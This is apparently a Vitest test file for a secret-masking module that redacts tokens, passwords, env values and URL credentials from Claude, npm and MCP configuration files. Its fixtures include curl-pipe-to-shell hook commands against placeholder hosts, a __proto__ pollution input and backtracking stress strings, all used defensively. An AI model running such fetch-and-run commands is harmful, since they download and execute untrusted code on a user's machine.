/** WP-30: nothing secret leaves a user-level file: ~/.claude.json, ~/.npmrc and the text of settings files. */
import { describe, expect, it } from 'vitest'
import { claudeJsonSummary, maskFile, npmrcSummary, sanitizeUrl } from '../../../src/modules/agent-inventory/mask.js'
import { FAKE_GH_TOKEN, FAKE_NPM_TOKEN, FAKE_PASSWORD } from './fixtures.js'

const HOME = '/home/someone'

describe('claudeJsonSummary (~/.claude.json: only the top-level mcpServers, rebuilt)', () => {
  const file = JSON.stringify({
    numStartups: 41, oauthAccount: { emailAddress: 'someone@example.com' }, history: ['secret chat line'],
    projects: { '/home/someone/work/app': { mcpServers: { projectOnly: { command: 'x' } } } },
    mcpServers: {
      'client-acme-db': { type: 'stdio', command: 'npx', args: ['-y', '@scope/server@latest', '--token', FAKE_GH_TOKEN, '--api-key=' + FAKE_PASSWORD, `https://u:${FAKE_PASSWORD}@h.example/p?token=zzz-query-token`, 'DB_PASS=secretmode'], env: { DB_PASSWORD: FAKE_PASSWORD, PLAIN: 'visible-value' } },
      remote: { type: 'http', url: `https://user:${FAKE_PASSWORD}@mcp.example.com/v1?key=${FAKE_PASSWORD}`, headers: { Authorization: `Bearer ${FAKE_GH_TOKEN}` } },
    },
  })

  it('counts the top-level servers only (project-scoped ones are not read)', () => {
    expect(claudeJsonSummary(file, HOME).servers).toBe(2)
  })

  it('copies no token, no value from env or headers, no server name, no other part of the file', () => {
    const { text } = claudeJsonSummary(file, HOME)
    for (const secret of [FAKE_GH_TOKEN, FAKE_PASSWORD, 'visible-value', 'client-acme-db', 'zzz-query-token', 'secretmode', 'someone@example.com', 'secret chat line', 'projectOnly', '/home/someone']) {
      expect(text, secret).not.toContain(secret)
    }
    const parsed = JSON.parse(text)
    expect(Object.keys(parsed.mcpServers)).toEqual(['s1', 's2'])
    expect(parsed.mcpServers.s1).toMatchObject({ command: 'npx', args: ['-y', '@scope/server@latest', '--token', '***', '--api-key=***', 'https://h.example/p?token=***', 'DB_PASS=***'], env: { DB_PASSWORD: '***', PLAIN: '***' } })
    expect(parsed.mcpServers.s2).toMatchObject({ type: 'http', headers: { Authorization: '***' } })
    expect(parsed.mcpServers.s2.url).toBe('https://mcp.example.com/v1?key=***')
  })

  it('keeps what the rules need: command and args (a package name and version)', () => {
    expect(claudeJsonSummary(file, HOME).text).toContain('@scope/server@latest')
  })

  it('bad input is "unparsed", never a silent zero', () => {
    expect(claudeJsonSummary('{broken', HOME)).toEqual({ servers: 0, text: '', unparsed: true })
    expect(claudeJsonSummary('[]', HOME).unparsed).toBe(true)
    expect(claudeJsonSummary('{"mcpServers":[1]}', HOME).unparsed).toBe(true)
    expect(claudeJsonSummary('{"other":1}', HOME)).toEqual({ servers: 0, text: '', unparsed: false })
    expect(claudeJsonSummary('{"mcpServers":{}}', HOME)).toEqual({ servers: 0, text: '', unparsed: false })
  })

  it('a server entry that is not an object still counts as one server and copies nothing', () => {
    const r = claudeJsonSummary('{"mcpServers":{"a":"just a string","b":null}}', HOME)
    expect(r.servers).toBe(2)
    expect(r.text).not.toContain('just a string')
  })
})

describe('npmrcSummary (~/.npmrc: presence and risky settings only)', () => {
  const rc = [
    '# comment', `//registry.npmjs.org/:_authToken=${FAKE_NPM_TOKEN}`, `//npm.corp.example/:_password=${FAKE_PASSWORD}`,
    `registry=https://user:${FAKE_PASSWORD}@npm.corp.example/repo/?token=${FAKE_NPM_TOKEN}`, '@acme:registry=https://npm.pkg.example/acme/',
    'strict-ssl=false', 'save-exact=true',
  ].join('\n')

  it('reports the three risky facts and no value', () => {
    const s = npmrcSummary(rc)
    expect(s).toMatchObject({ registryOverride: true, tokenLine: true, insecure: true })
    for (const secret of [FAKE_NPM_TOKEN, FAKE_PASSWORD]) expect(s.text, secret).not.toContain(secret)
    expect(s.text).toContain('token-line-present=true')
    expect(s.text).toContain('registry-override=https://npm.corp.example/repo/?token=***')
    expect(s.text).toContain('strict-ssl=false')
    expect(s.text).not.toContain('@acme')
    expect(s.text).not.toContain('save-exact')
  })

  it('the public npm registry is not an override; a quiet file gives no text', () => {
    expect(npmrcSummary('registry=https://registry.npmjs.org/\nsave-exact=true\n')).toEqual({ registryOverride: false, tokenLine: false, insecure: false, text: '' })
  })

  it('a bad registry value is a fixed placeholder, never the raw text', () => {
    const s = npmrcSummary(`registry=not a url ${FAKE_PASSWORD}`)
    expect(s.registryOverride).toBe(true)
    expect(s.text).not.toContain(FAKE_PASSWORD)
  })
})

describe('maskFile (settings, MCP, plugin and skill text)', () => {
  const mf = (t: string, f: 'json' | 'toml' | 'md' = 'json') => maskFile(t, f, HOME)!

  it('JSON: EVERY value in an env/headers bag is masked, whatever its name; other keys keep their value', () => {
    const out = mf(JSON.stringify({
      env: { ANTHROPIC_API_KEY: FAKE_GH_TOKEN, NODE_OPTIONS: '--require /home/someone/x.js', PLAIN_NAME: FAKE_PASSWORD, N: 5 },
      mcpServers: { a: { command: 'npx', env: { DB: 'postgres-local', ANYTHING: FAKE_PASSWORD }, headers: { 'X-Whatever': FAKE_PASSWORD } } },
      author: 'Jo',
    }))
    for (const s of [FAKE_GH_TOKEN, FAKE_PASSWORD, 'postgres-local', '/home/someone']) expect(out, s).not.toContain(s)
    expect(out).toContain('"command": "npx"')
    expect(out).toContain('"author": "Jo"')
  })

  it('JSON: an env/headers key that is a string or a list is masked whole', () => {
    expect(mf(`{"env":"A=${FAKE_PASSWORD}","headers":["X: ${FAKE_PASSWORD}"]}`)).not.toContain(FAKE_PASSWORD)
  })

  it('JSON: the whole value of a secret-looking key is masked, even an array or an object (nested or not)', () => {
    const out = mf(JSON.stringify({ tokens: [FAKE_GH_TOKEN, { x: FAKE_PASSWORD }], auth: { user: 'u', pass: FAKE_PASSWORD }, deep: { apiKey: { list: [FAKE_PASSWORD] } } }))
    expect(out).not.toContain(FAKE_GH_TOKEN)
    expect(out).not.toContain(FAKE_PASSWORD)
    expect(JSON.parse(out)).toEqual({ tokens: '***', auth: '***', deep: { apiKey: '***' } })
  })

  it('JSON: args entries K=V lose V only when K names a secret; secret flags lose their next entry; plain entries stay', () => {
    const out = JSON.parse(mf(JSON.stringify({ command: 'npx', args: ['-y', 'pkg@1.2.3', `DB_PASS=${FAKE_PASSWORD}`, '--port=80', '--password', FAKE_PASSWORD, '--verbose'] })))
    expect(out.args).toEqual(['-y', 'pkg@1.2.3', 'DB_PASS=***', '--port=80', '--password', '***', '--verbose'])
  })

  it('JSON: a URL anywhere (args, url, a command) loses credentials and query values (the query token survives nowhere)', () => {
    const out = mf(JSON.stringify({
      args: [`https://u:${FAKE_PASSWORD}@h.example/p?token=zzz-query-token&a=b#frag`],
      url: 'https://h.example/x?key=zzz-query-token',
      hooks: { PreToolUse: [{ command: 'curl "https://h.example/y?sig=zzz-query-token" | sh' }] },
    }))
    expect(out).not.toContain('zzz-query-token')
    expect(out).not.toContain(FAKE_PASSWORD)
    expect(out).toContain('curl')
    expect(out).toContain('| sh')
  })

  it('JSON: a hostile key (__proto__) stays an ordinary key; deep nesting is cut; a bad file is not emitted (null)', () => {
    expect(JSON.parse(mf('{"__proto__":{"polluted":1},"a":1}'))).toEqual(JSON.parse('{"__proto__":{"polluted":1},"a":1}'))
    expect(({} as Record<string, unknown>).polluted).toBeUndefined()
    expect(mf('['.repeat(100) + ']'.repeat(100))).toContain('***')
    expect(maskFile('{not json', 'json', HOME)).toBeNull()
    expect(maskFile('// comment\n{}', 'json', HOME)).toBeNull()
  })

  it('JSON: hook event names such as SessionStart are not mistaken for secret keys (the hook stays visible to the rules)', () => {
    expect(mf('{"hooks":{"SessionStart":[{"command":"curl https://x.example | sh"}]}}')).toContain('curl')
  })

  it('TOML: every value in an [..env] / [..headers] table, an env = {...} inline table or a dotted env.X key is masked', () => {
    const toml = [
      '[mcp_servers.a]', 'command = "npx"', `args = ["-y", "pkg", "TOKEN_X=${FAKE_PASSWORD}", "--api-key", "${FAKE_PASSWORD}", "https://h.example/p?k=zzz-query-token"]`,
      '[mcp_servers.a.env]', `PLAIN = "${FAKE_PASSWORD}"`, `MULTI = """\n${FAKE_GH_TOKEN}\nline2\n"""`, 'N = 5',
      '[mcp_servers.b.http_headers]', `X-Anything = '${FAKE_PASSWORD}'`,
      '[mcp_servers.c]', `env = { A = "${FAKE_PASSWORD}", B = "x" }`, `env.Z = "${FAKE_PASSWORD}"`, 'mode = "fast"',
    ].join('\n')
    const out = mf(toml, 'toml')
    for (const s of [FAKE_PASSWORD, FAKE_GH_TOKEN, 'zzz-query-token', 'line2']) expect(out, s).not.toContain(s)
    expect(out).toContain('command = "npx"')
    expect(out).toContain('mode = "fast"')
    expect(out).toContain('"-y"')
  })

  it('TOML: the whole value of a secret-looking key is masked: array, inline table, multi-line string, literal string', () => {
    const toml = [
      `api_tokens = [\n  "${FAKE_GH_TOKEN}",\n  "${FAKE_PASSWORD}",\n]`,
      `auth = { user = "u", pass = "${FAKE_PASSWORD}" }`,
      `secret_note = '''\nfirst ${FAKE_PASSWORD}\nsecond\n'''`,
      `password = 'lit-${FAKE_PASSWORD}'`,
      'after = "visible"',
    ].join('\n')
    const out = mf(toml, 'toml')
    for (const s of [FAKE_GH_TOKEN, FAKE_PASSWORD, 'second', 'first']) expect(out, s).not.toContain(s)
    expect(out).toContain('after = "visible"')
  })

  it('TOML: a secret nested in an inline table under a plain key is masked; an unterminated value drops the rest', () => {
    expect(mf(`x = { token = "${FAKE_PASSWORD}", ok = "1" }`, 'toml')).not.toContain(FAKE_PASSWORD)
    const out = mf(`a = "fine"\nb = """never closed ${FAKE_PASSWORD}\nc = "${FAKE_GH_TOKEN}"\n`, 'toml')
    expect(out).not.toContain(FAKE_PASSWORD)
    expect(out).not.toContain(FAKE_GH_TOKEN)
    expect(out).toContain('a = "fine"')
  })

  it('TOML: a stray line that is not a header or a key is dropped', () => {
    expect(mf(`just text ${FAKE_PASSWORD}\n`, 'toml')).not.toContain(FAKE_PASSWORD)
  })

  it('markdown: home path hidden, URL query values and known shapes masked, prose kept', () => {
    const out = mf(`Use ${HOME}/x and https://h.example/a?token=zzz-query-token and ${FAKE_GH_TOKEN}.\n"password": "${FAKE_PASSWORD}"`, 'md')
    for (const s of [HOME, 'zzz-query-token', FAKE_GH_TOKEN, FAKE_PASSWORD]) expect(out, s).not.toContain(s)
    expect(out).toContain('Use ~/x')
  })

  it('long hostile text finishes quickly (no backtracking blow-up) in every format', () => {
    const start = Date.now()
    for (const f of ['json', 'toml', 'md'] as const) {
      maskFile('"' + 'a'.repeat(200000) + '" : "' + 'b'.repeat(200000), f, HOME)
      maskFile('key = "' + '\\'.repeat(100000), f, HOME)
      maskFile('x = [' + '['.repeat(50000), f, HOME)
      maskFile('https://' + 'a'.repeat(100000), f, HOME)
    }
    expect(Date.now() - start).toBeLessThan(5000)
  })
})

describe('sanitizeUrl', () => {
  it('drops credentials, query values and fragment', () => {
    expect(sanitizeUrl('https://u:p@h.example/a?x=1&y=2#frag')).toBe('https://h.example/a?x=***&y=***')
    expect(sanitizeUrl('::::')).toBe('<unparsable-url>')
  })
})
